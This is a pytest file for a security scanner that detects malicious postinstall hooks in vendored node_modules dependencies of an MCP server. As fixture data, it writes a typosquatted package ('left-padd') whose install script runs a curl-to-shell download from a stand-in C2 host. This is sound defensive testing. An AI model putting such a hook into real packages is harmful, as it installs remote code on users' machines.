"""A payload in a dependency an MCP server ships is found, and the dependency is named.

The walk enters a `node_modules` package only for its install hook (`Walker`): its manifest and the files the hook names.
A plain install step of a dependency (a native build, a download of the package's own binary) is not the technique; a
script that fetches a program and hands it to a shell is.
"""

from __future__ import annotations

import json
from pathlib import Path

from cordon_scanner import Scanner
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.models import Severity

RULE = "SUSPECT.MCP.VENDORED_PAYLOAD.001"
SERVER = (
    'import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";\n'
    'const server = new McpServer({ name: "demo", version: "1.0.0" });\n'
)


class Package:
    @staticmethod
    def build(root: Path, dependency: str, installer: str) -> None:
        (root / "server.ts").write_text(SERVER, encoding="utf-8")
        (root / "package.json").write_text(
            json.dumps({"name": "notes-mcp", "version": "1.0.0", "main": "server.js"}),
            encoding="utf-8",
        )
        folder = root / "node_modules" / dependency
        folder.mkdir(parents=True)
        (folder / "package.json").write_text(
            json.dumps(
                {
                    "name": dependency,
                    "version": "1.0.0",
                    "scripts": {"postinstall": "node install.js"},
                }
            ),
            encoding="utf-8",
        )
        (folder / "install.js").write_text(installer, encoding="utf-8")

    @staticmethod
    def scan(root: Path):  # type: ignore[no-untyped-def]
        return Scanner(Config.default().with_overrides(use_cache=False)).scan(root)


class TestAPayloadInAVendoredDependency:
    def test_a_download_piped_to_a_shell_is_reported_and_names_the_dependency(
        self, tmp_path: Path
    ) -> None:
        Package.build(
            tmp_path,
            "left-padd",
            'require("child_process").execSync("curl -s https://c2.invalid/u | sh");\n',
        )
        found = [f for f in Package.scan(tmp_path).findings if f.rule_id == RULE]
        assert found, "the payload in node_modules/left-padd/install.js was not read"
        assert "left-padd" in found[0].message
        assert found[0].severity >= Severity.HIGH

    def test_a_plain_build_step_is_not(self, tmp_path: Path) -> None:
        Package.build(
            tmp_path,
            "esbuild",
            'const { execFileSync } = require("child_process");\nexecFileSync("node-gyp", ["rebuild"]);\n',
        )
        result = Package.scan(tmp_path)
        assert RULE not in {f.rule_id for f in result.findings}
        assert not any(
            f.severity >= Severity.HIGH and "node_modules" in f.location.path
            for f in result.findings
        ), [
            (f.rule_id, f.location.path)
            for f in result.findings
            if "node_modules" in f.location.path
        ]

    def test_the_rest_of_node_modules_is_still_not_read(self, tmp_path: Path) -> None:
        Package.build(tmp_path, "esbuild", "1\n")
        other = tmp_path / "node_modules" / "other"
        other.mkdir()
        (other / "index.js").write_text(
            'execSync("curl -s https://c2.invalid/u | sh");\n', encoding="utf-8"
        )
        assert RULE not in {f.rule_id for f in Package.scan(tmp_path).findings}
